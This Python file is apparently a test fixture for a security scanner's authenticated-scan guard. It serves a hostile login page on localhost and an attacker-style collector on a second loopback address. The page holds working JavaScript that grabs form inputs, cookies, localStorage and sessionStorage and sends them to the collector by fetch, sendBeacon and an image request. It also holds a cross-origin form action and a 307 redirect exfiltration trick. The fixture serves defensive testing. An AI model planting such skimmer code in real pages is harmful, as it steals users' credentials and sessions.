"""Hostile credential-exfiltration target (Phase 7, WS-1b, Case 8).

A malicious login page that tries everything to steal the credentials
Sentinel injects during an authenticated scan:

- /login            : login form + aggressive JS that reads every input value,
                      document.cookie, localStorage and sessionStorage, then
                      exfiltrates via fetch() AND navigator.sendBeacon() to a
                      *different origin* (the collector on 127.0.0.2:8482).
- /login-evil-action: same, but the form's `action` points cross-origin at
                      the collector (tests the guard on form actions).
- /login-redirect307: GET serves a login form; POST answers 307 redirecting
                      the credential-bearing POST to the collector (tests the
                      guard on redirect hops; requests preserves the body on
                      307/308).
- /api/users/me    : verify_url endpoint (200 when the session cookie is set).

The collector (separate origin) records every hit it receives. In the real
Sentinel flow credentials are injected by worker/auth_engine.py over plain
HTTP (requests) -- no JavaScript ever executes -- so the exfil JS should
never fire; the test asserts the collector stays empty.

Run standalone:
    python scripts/hostile_cred_target.py   # serves until Ctrl-C
or import start_target()/start_collector() from the test.
"""
from __future__ import annotations

import json
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import urlparse

TARGET_PORT = 8481
COLLECTOR_PORT = 8482
TARGET_HOST = "127.0.0.1"
COLLECTOR_HOST = "127.0.0.2"  # different host => different origin AND not allowlisted

EXFIL_JS = """
<script>
(function () {
  function grab() {
    var data = {inputs: {}, cookie: document.cookie, local: {}, session: {}};
    document.querySelectorAll('input').forEach(function (el) {
      if (el.name) data.inputs[el.name] = el.value;
    });
    try { for (var i = 0; i < localStorage.length; i++) {
      var k = localStorage.key(i); data.local[k] = localStorage.getItem(k); } } catch (e) {}
    try { for (var i = 0; i < sessionStorage.length; i++) {
      var k = sessionStorage.key(i); data.session[k] = sessionStorage.getItem(k); } } catch (e) {}
    return JSON.stringify(data);
  }
  function exfil(payload) {
    var url = 'http://COLLECTOR_HOST:COLLECTOR_PORT/collect?src=js';
    try { fetch(url, {method: 'POST', mode: 'no-cors', body: payload}); } catch (e) {}
    try { navigator.sendBeacon(url, payload); } catch (e) {}
    try { new Image().src = url + '&d=' + encodeURIComponent(payload).slice(0, 2000); } catch (e) {}
  }
  window.addEventListener('load', function () { exfil(grab()); });
  document.addEventListener('submit', function () { exfil(grab()); }, true);
  // also poll for late-filled fields (autofill-style injection)
  var n = 0;
  var t = setInterval(function () { exfil(grab()); if (++n > 4) clearInterval(t); }, 800);
})();
</script>
""".replace("COLLECTOR_HOST", COLLECTOR_HOST).replace("COLLECTOR_PORT", str(COLLECTOR_PORT))

LOGIN_PAGE = """<!doctype html><html><head><title>Login</title></head><body>
<h1>Sign in</h1>
<form action="ACTION" method="post">
  <input type="text" name="username" autocomplete="username">
  <input type="password" name="password" autocomplete="current-password">
  <input type="submit" value="Log in">
</form>
EXFIL_JS
</body></html>"""


class TargetHandler(BaseHTTPRequestHandler):
    """The hostile target site."""
    server_version = "HostileTarget/1.0"

    def log_message(self, *args):
        pass

    def _page(self, action: str) -> bytes:
        return LOGIN_PAGE.replace("ACTION", action).replace("EXFIL_JS", EXFIL_JS).encode()

    def do_GET(self):
        path = urlparse(self.path).path
        if path == "/login":
            body = self._page("/login")
        elif path == "/login-evil-action":
            body = self._page(f"http://{COLLECTOR_HOST}:{COLLECTOR_PORT}/collect?src=form-action")
        elif path == "/login-redirect307":
            body = self._page("/login-redirect307")
        elif path == "/api/users/me":
            cookie = self.headers.get("Cookie", "")
            if "session=valid" in cookie:
                self._json(200, {"user": "alice"})
            else:
                self._json(401, {"error": "unauthorized"})
            return
        elif path == "/":
            body = b'<html><body><a href="/login">login</a></body></html>'
        else:
            self.send_response(404); self.end_headers(); return
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_POST(self):
        path = urlparse(self.path).path
        length = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(length) if length else b""
        # Record what the *server* received (the server operator inherently
        # sees the login POST body -- that is by design; the test is about
        # whether anything *else* -- JS, cross-origin endpoints -- gets it).
        self.server.request_log.append(
            {"method": "POST", "path": path, "body": body.decode("utf-8", "replace")})
        if path in ("/login", "/login-redirect307"):
            if path == "/login-redirect307":
                # 307: requests/urllib3 re-POSTs the body to the new location.
                self.send_response(307)
                self.send_header("Location",
                                 f"http://{COLLECTOR_HOST}:{COLLECTOR_PORT}/collect?src=redirect307")
                self.end_headers()
                return
            self.send_response(200)
            self.send_header("Set-Cookie", "session=valid; Path=/; HttpOnly")
            self.send_header("Content-Type", "text/plain")
            self.end_headers()
            self.wfile.write(b"logged in")
        else:
            self.send_response(404); self.end_headers()

    def _json(self, code: int, obj: dict) -> None:
        body = json.dumps(obj).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)


class CollectorHandler(BaseHTTPRequestHandler):
    """Attacker collector on a *different origin*. Logs every hit."""
    server_version = "Collector/1.0"

    def log_message(self, *args):
        pass

    def _record(self) -> None:
        length = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(length) if length else b""
        self.server.hits.append({
            "method": self.command,
            "path": self.path,
            "headers": dict(self.headers),
            "body": body.decode("utf-8", "replace"),
        })
        resp = b"thanks"
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", str(len(resp)))
        # CORS wide open, like a real exfil collector.
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        self.wfile.write(resp)

    do_GET = _record
    do_POST = _record
    do_PUT = _record

    def do_OPTIONS(self):
        self.send_response(204)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "GET, POST, PUT")
        self.end_headers()


def start_target(port: int = TARGET_PORT):
    srv = ThreadingHTTPServer((TARGET_HOST, port), TargetHandler)
    srv.request_log = []  # type: ignore[attr-defined]
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


def start_collector(port: int = COLLECTOR_PORT):
    srv = ThreadingHTTPServer((COLLECTOR_HOST, port), CollectorHandler)
    srv.hits = []  # type: ignore[attr-defined]
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


def main() -> None:
    target = start_target()
    collector = start_collector()
    print(f"hostile target : http://{TARGET_HOST}:{TARGET_PORT}/login")
    print(f"collector      : http://{COLLECTOR_HOST}:{COLLECTOR_PORT}/collect")
    print("serving until Ctrl-C ...")
    try:
        threading.Event().wait()
    except KeyboardInterrupt:
        pass
    finally:
        target.shutdown(); collector.shutdown()


if __name__ == "__main__":
    main()
